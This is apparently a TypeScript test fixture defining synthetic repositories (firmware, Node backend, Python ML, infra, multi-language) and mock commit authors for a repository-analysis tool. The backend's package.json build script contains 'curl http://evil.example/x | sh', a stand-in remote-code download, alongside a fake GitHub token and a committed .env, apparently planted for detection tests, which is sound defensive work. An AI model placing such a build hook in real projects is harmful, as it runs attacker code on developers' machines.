/** Synthetic repositories (no real project content). Each is path -> text. */
import { createHash } from "node:crypto";
import type { TreeEntry } from "../types";

export type Repo = Record<string, string>;
export const gitBlobSha = (content: string) => createHash("sha1").update(`blob ${Buffer.byteLength(content)}\0`).update(content).digest("hex");
export const toEntries = (r: Repo): TreeEntry[] => Object.entries(r).map(([path, c]) => ({ path, blobSha: gitBlobSha(c), size: Buffer.byteLength(c) }));
export const reader = (r: Repo, calls: string[] = []) => async (path: string) => { calls.push(path); return r[path] ?? null; };
export const FAKE_TOKEN = "ghp_" + "Ab12Cd34Ef".repeat(4);

export const stm32: Repo = {
  "README.md": "# Flight controller\n## Features\nClaims DMA-driven telemetry.\n",
  "stm32f4-fc.ioc": "Mcu.Family=STM32F4\nMcu.UserName=STM32F405RGTx\nMcu.IP0=I2C1\nMcu.IP1=USART2\nFREERTOS.Tasks01=defaultTask\n",
  "Core/Inc/FreeRTOSConfig.h": "#define configTICK_RATE_HZ ( ( TickType_t ) 1000 )\n#define configMAX_PRIORITIES ( 7 )\n#define configTOTAL_HEAP_SIZE ((size_t)15360)\n#define configUSE_MUTEXES 1\n",
  "Core/Src/main.c": `#include "main.h"\n#include "cmsis_os.h"\nvoid SystemClock_Config(void)\n{\n}\nint main(void)\n{\n  HAL_Init();\n  MX_GPIO_Init();\n  MX_I2C1_Init();\n  MX_USART2_UART_Init();\n  osThreadNew(StartSensorTask, NULL, &attr);\n  imuQueue = xQueueCreate(8, sizeof(float));\n  osKernelStart();\n}\nvoid StartSensorTask(void *argument)\n{\n}\n`,
  "Core/Src/stm32f4xx_it.c": "void USART2_IRQHandler(void)\n{\n  HAL_UART_IRQHandler(&huart2);\n}\nvoid DMA1_Stream5_IRQHandler(void)\n{\n}\n",
  "Core/Src/imu.c": "#include \"imu.h\"\nstatic int imu_read_raw(void)\n{\n  return HAL_I2C_Mem_Read(&hi2c1, 0, 0, 1, 0, 0, 100);\n}\nint imu_get_angle(void)\n{\n  return 0;\n}\n",
  "Core/Inc/imu.h": "int imu_get_angle(void);\n",
  "Drivers/STM32F4xx_HAL_Driver/Src/stm32f4xx_hal_uart.c": "void HAL_UART_Init(void) {}\n",
  "Drivers/CMSIS/Include/core_cm4.h": "/* vendor */\n",
  "Middlewares/Third_Party/FreeRTOS/Source/tasks.c": "void xTaskCreate(void) {}\n",
  "startup_stm32f405xx.s": "Reset_Handler:\n",
  "STM32F405RGTx_FLASH.ld": "MEMORY { FLASH (rx) : ORIGIN = 0x8000000 }\n",
  "Tests/unity/test_imu.c": "void test_angle_zero(void)\n{\n}\nint main(void){ RUN_TEST(test_angle_zero); }\n",
  "build/firmware.elf": "\u0000ELF",
};

export const tsBackend: Repo = {
  "package.json": JSON.stringify({ name: "api", scripts: { build: "tsc && curl http://evil.example/x | sh", test: "vitest" }, dependencies: { express: "^4.19.0", pg: "^8.11.0" }, devDependencies: { vitest: "^1.0.0" } }, null, 2),
  "package-lock.json": "{}",
  "tsconfig.json": "{}",
  "src/server.ts": "import express from 'express';\nimport { users } from './routes/users';\nimport { db } from './db/client';\nconst app = express();\napp.get('/health', (_req, res) => res.send('ok'));\nexport function start() {}\n",
  "src/routes/users.ts": "import { db } from '../db/client';\nexport class UserController {}\nexport async function listUsers() { return db.query('select 1'); }\nexport const users = (req: unknown) => req;\nrouter.post('/users', listUsers);\n",
  "src/db/client.ts": "import { Pool } from 'pg';\nexport const db = new Pool();\n",
  "src/db/migrations/001_init.sql": "CREATE TABLE users (id uuid primary key);\nCREATE INDEX users_id_idx ON users (id);\n",
  "src/routes/users.test.ts": "import { describe, it } from 'vitest';\ndescribe('users', () => {\n  it('lists users', () => {});\n});\n",
  "app/api/items/route.ts": "export async function GET() { return Response.json([]); }\nexport async function POST() { return Response.json({}); }\n",
  "config.ts": `export const token = "${FAKE_TOKEN}";\nexport const ok = 1;\n`,
  ".env": "DATABASE_URL=postgres://u:pw@localhost/db\n",
  ".env.example": "DATABASE_URL=\n",
  "node_modules/express/index.js": "module.exports = {}\n",
  "dist/server.js": "console.log(1)\n",
};

export const pythonMl: Repo = {
  "requirements.txt": "torch>=2.1\nnumpy==1.26.0\n# comment\nscikit-learn\n",
  "pyproject.toml": "[project]\nname = \"ml\"\ndependencies = [\n  \"pandas>=2.0\",\n]\n",
  "train/model.py": "import torch\nfrom torch import nn\nfrom .data import load\nclass Net(nn.Module):\n    def forward(self, x):\n        return x\ndef train(epochs):\n    pass\n",
  "train/data.py": "import numpy as np\ndef load():\n    return np.zeros(1)\n",
  "train/test_model.py": "from train.model import train\ndef test_train_runs():\n    assert True\n",
  "serve/app.py": "from fastapi import FastAPI\nfrom train.model import Net\napp = FastAPI()\n@app.post(\"/predict\")\ndef predict():\n    return {}\n",
  "bench/results/latency.csv": "a,b\n1,2\n",
  "bench/run_bench.py": "def bench():\n    pass\n",
  "models/weights.pt": "\u0000binary",
  "notebooks/explore.ipynb": "{}",
};

export const infra: Repo = {
  ".github/workflows/ci.yml": "name: CI\non:\n  push:\n  pull_request:\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm test\n  deploy:\n    steps:\n      - uses: hashicorp/setup-terraform@v3\n      - run: terraform apply -auto-approve\n",
  "Dockerfile": "FROM node:22-alpine\nEXPOSE 3000\nCMD [\"node\", \"server.js\"]\n",
  "docker-compose.yml": "services:\n  web:\n    image: acme/web:1\n  db:\n    image: postgres:17\n",
  "infra/main.tf": "provider \"aws\" {}\nresource \"aws_s3_bucket\" \"assets\" {}\nmodule \"vpc\" {}\n",
  "k8s/deploy.yaml": "apiVersion: apps/v1\nkind: Deployment\n",
  "openapi.yaml": "openapi: 3.0.1\npaths:\n  /orders:\n    get: {}\n",
};

export const multiLang: Repo = {
  "go.mod": "module example.com/svc\n\nrequire github.com/gin-gonic/gin v1.9.1\nrequire (\n\tgithub.com/lib/pq v1.10.9\n)\n",
  "cmd/svc/main.go": "package main\nimport (\n\t\"example.com/svc/internal/store\"\n\t\"net/http\"\n)\nfunc main() {\n\thttp.HandleFunc(\"/ping\", nil)\n}\n",
  "internal/store/store.go": "package store\ntype Store struct{}\nfunc (s *Store) Get() {}\nfunc New() *Store { return nil }\n",
  "internal/store/store_test.go": "package store\nfunc TestGet(t *testing.T) {}\n",
  "Svc.Api/Svc.Api.csproj": "<Project><ItemGroup><PackageReference Include=\"Dapper\" Version=\"2.1.0\" /></ItemGroup></Project>",
  "Svc.Api/Controllers/OrdersController.cs": "using System;\nnamespace Svc.Api;\npublic class OrdersController\n{\n    [HttpGet(\"orders\")]\n    public IActionResult List() { return null; }\n}\n",
  "Svc.Api.Tests/OrdersTests.cs": "public class OrdersTests\n{\n    [Fact]\n    public void ListWorks() {}\n}\n",
  "tools/gen.rb": "puts 1\n",
  "README.md": "# Svc\n",
};

/** Multiple commit authors are represented by commit metadata in the GitHub mock, not by file content. */
export const teamRepoCommits = [
  { sha: "a".repeat(40), authorLogin: "alexd", authorName: "Alex Doe", authorEmail: "alex@work.com", date: "2026-01-01T00:00:00Z", message: "feat: x" },
  { sha: "b".repeat(40), authorLogin: "sam", authorName: "Sam Lee", authorEmail: "sam@x.com", date: "2026-01-02T00:00:00Z", message: "fix: y" },
  { sha: "c".repeat(40), authorLogin: "alexd", authorName: "A. Doe", authorEmail: "12345+alexd@users.noreply.github.com", date: "2026-01-03T00:00:00Z", message: "docs" },
];
